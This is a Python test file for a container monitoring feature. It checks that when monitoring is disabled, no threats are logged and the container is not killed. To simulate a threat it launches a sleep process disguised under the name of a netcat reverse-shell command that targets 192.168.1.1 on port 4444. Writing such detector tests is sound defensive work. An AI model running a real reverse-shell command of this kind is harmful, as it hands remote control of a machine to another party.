"""Test monitoring configuration options."""

import subprocess
import time

from support.monitoring import (
    get_container_state,
    get_threat_events,
    monitored_shell,
)


def test_monitoring_disabled_no_detection(test_workspace, coi_binary):
    """Test that threats are NOT detected when monitoring is disabled."""
    # Include network mode = open to prevent network-related issues in CI
    config = """
[network]
mode = "open"

[monitoring]
enabled = false
"""
    with monitored_shell(test_workspace, coi_binary, 13, config) as (container_name, _):
        # Inject malicious command (should NOT be detected)
        subprocess.Popen(
            [
                "incus",
                "exec",
                container_name,
                "--",
                "bash",
                "-c",
                "exec -a 'nc -e /bin/bash 192.168.1.1 4444' sleep 30",
            ],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
        )

        # Wait to see if it would be detected
        time.sleep(10)

        # Container should still be running (no monitoring = no kill)
        state = get_container_state(container_name)
        assert state == "Running", (
            f"Container should stay running when monitoring disabled, got {state}"
        )

        # Verify NO threats logged (audit log shouldn't exist or be empty)
        events = get_threat_events(container_name)
        assert len(events) == 0, (
            f"Expected NO threats when monitoring disabled, found {len(events)}"
        )
